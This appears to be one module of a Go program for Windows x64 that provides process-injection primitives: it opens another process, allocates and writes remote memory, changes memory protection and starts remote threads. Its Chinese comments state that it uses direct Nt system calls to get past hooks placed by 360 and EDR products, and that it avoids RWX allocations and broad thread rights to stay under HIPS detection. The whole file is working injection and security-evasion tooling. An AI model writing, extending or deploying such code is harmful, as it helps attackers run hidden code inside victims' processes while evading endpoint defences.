//go:build windows && amd64

package main

// 注入/远程内存原语（Windows x64）。
//
// 全部优先走 Nt 直接系统调用（见 ntdll_windows_amd64.go）：
//   - 绕开 360 / EDR 在 ntdll 上对 OpenProcess / VirtualAllocEx /
//     WriteProcessMemory / CreateRemoteThread 的用户态挂钩；
//   - 远程内存按「先 RW 写入、再按节改保护」的方式落地，不再申请 RWX
//     （PAGE_EXECUTE_READWRITE 的远程分配是 HIPS 的强特征）。
//
// Nt 层不可用时自动退回 kernel32：功能优先，隐蔽性次之。

import (
	"errors"
	"fmt"
	"syscall"
	"unsafe"
)

const (
	// 远程线程只需要同步与查询权限；最小权限是 360 HIPS 判定的重要因素。
	injThreadAccess = ntAccessThreadSynchronize | ntAccessThreadQueryInformation
)

var (
	injKernel32 = syscall.NewLazyDLL("kernel32.dll")

	injVirtualAllocEx     = injKernel32.NewProc("VirtualAllocEx")
	injVirtualFreeEx      = injKernel32.NewProc("VirtualFreeEx")
	injVirtualProtectEx   = injKernel32.NewProc("VirtualProtectEx")
	injWriteProcessMemory = injKernel32.NewProc("WriteProcessMemory")
	injReadProcessMemory  = injKernel32.NewProc("ReadProcessMemory")
	injCreateRemoteThread = injKernel32.NewProc("CreateRemoteThread")
	injWaitForSingle      = injKernel32.NewProc("WaitForSingleObject")
	injGetExitCodeThread  = injKernel32.NewProc("GetExitCodeThread")
	injFlushInstruction   = injKernel32.NewProc("FlushInstructionCache")
)

// winOpenProcess 打开进程：优先 NtOpenProcess。
func winOpenProcess(pid uint32, access uint32) (syscall.Handle, error) {
	ntInit()
	if ntL.ready {
		if h, err := ntOpenProcess(pid, access); err == nil {
			return h, nil
		}
	}
	h, err := syscall.OpenProcess(access, false, pid)
	if err != nil {
		return 0, err
	}
	return h, nil
}

// winAllocRemote 在目标进程内分配内存：优先 NtAllocateVirtualMemory。
func winAllocRemote(h syscall.Handle, size uintptr, protect uint32) (uintptr, error) {
	if ntAvailable() {
		base := uintptr(0)
		sz := size
		if err := ntAllocateVirtualMemory(h, &base, &sz, ntMemCommit|ntMemReserve, protect); err == nil && base != 0 {
			return base, nil
		}
	}
	addr, _, lastErr := injVirtualAllocEx.Call(uintptr(h), 0, size,
		injMemCommit|injMemReserve, uintptr(protect))
	if addr == 0 {
		return 0, fmt.Errorf("远程内存分配失败：%v", lastErr)
	}
	return addr, nil
}

// winWriteRemote 写目标进程内存：优先 NtWriteVirtualMemory。
func winWriteRemote(h syscall.Handle, addr uintptr, data []byte) error {
	if len(data) == 0 {
		return nil
	}
	if ntAvailable() {
		if err := ntWriteVirtualMemory(h, addr, data); err == nil {
			return nil
		}
	}
	var written uintptr
	ok, _, lastErr := injWriteProcessMemory.Call(uintptr(h), addr,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)), uintptr(unsafe.Pointer(&written)))
	if ok == 0 {
		return fmt.Errorf("写入远程内存失败：%v", lastErr)
	}
	if written != uintptr(len(data)) {
		return fmt.Errorf("写入远程内存不完整：%d/%d", written, len(data))
	}
	return nil
}

// winReadRemote 读目标进程内存：优先 NtReadVirtualMemory。
func winReadRemote(h syscall.Handle, addr uintptr, buf []byte) error {
	if len(buf) == 0 {
		return nil
	}
	if ntAvailable() {
		if err := ntReadVirtualMemory(h, addr, buf); err == nil {
			return nil
		}
	}
	var read uintptr
	ok, _, lastErr := injReadProcessMemory.Call(uintptr(h), addr,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), uintptr(unsafe.Pointer(&read)))
	if ok == 0 {
		return fmt.Errorf("读取远程内存失败：%v", lastErr)
	}
	return nil
}

// winProtectRemote 改目标进程内存保护：优先 NtProtectVirtualMemory。
func winProtectRemote(h syscall.Handle, addr, size uintptr, protect uint32) (uint32, error) {
	if ntAvailable() {
		base := addr
		sz := size
		var old uint32
		if err := ntProtectVirtualMemory(h, &base, &sz, protect, &old); err == nil {
			return old, nil
		}
	}
	var old uint32
	ok, _, lastErr := injVirtualProtectEx.Call(uintptr(h), addr, size, uintptr(protect),
		uintptr(unsafe.Pointer(&old)))
	if ok == 0 {
		return 0, fmt.Errorf("修改远程内存保护失败：%v", lastErr)
	}
	return old, nil
}

// winFreeRemote 释放目标进程内存：优先 NtFreeVirtualMemory。
func winFreeRemote(h syscall.Handle, addr, size uintptr) error {
	if ntAvailable() {
		if err := ntFreeVirtualMemory(h, addr, size, ntMemRelease); err == nil {
			return nil
		}
	}
	ok, _, lastErr := injVirtualFreeEx.Call(uintptr(h), addr, 0, injMemRelease)
	if ok == 0 {
		return fmt.Errorf("释放远程内存失败：%v", lastErr)
	}
	return nil
}

// winCreateRemoteThread 在目标进程内起线程：优先 NtCreateThreadEx。
func winCreateRemoteThread(h syscall.Handle, entry uintptr) (syscall.Handle, error) {
	if ntAvailable() {
		if th, err := ntCreateThreadEx(h, entry, injThreadAccess); err == nil {
			return th, nil
		}
	}
	th, _, lastErr := injCreateRemoteThread.Call(uintptr(h), 0, 0, entry, 0, 0, 0)
	if th == 0 {
		return 0, fmt.Errorf("创建远程线程失败：%v", lastErr)
	}
	return syscall.Handle(th), nil
}

// winWaitThread 等待线程结束；返回 true 表示已结束（未超时）。
func winWaitThread(th syscall.Handle, millis uint32) bool {
	r, _, _ := injWaitForSingle.Call(uintptr(th), uintptr(millis))
	return r == 0 // WAIT_OBJECT_0
}

// winThreadExitCode 取线程退出码。
func winThreadExitCode(th syscall.Handle) uint32 {
	var code uint32
	injGetExitCodeThread.Call(uintptr(th), uintptr(unsafe.Pointer(&code)))
	return code
}

// winFlushInstructionCache 冲刷指令缓存（写入可执行代码后必须调用）。
func winFlushInstructionCache(h syscall.Handle) {
	injFlushInstruction.Call(uintptr(h), 0, 0)
}

// win32LastError 把 LazyProc.Call 的 LastError 归一成可读错误。
func win32LastError(lastErr error) error {
	if lastErr == nil {
		return errors.New("未知 Win32 错误")
	}
	if errno, ok := lastErr.(syscall.Errno); ok && errno == 0 {
		return errors.New("Win32 错误码 0（未知失败）")
	}
	return lastErr
}
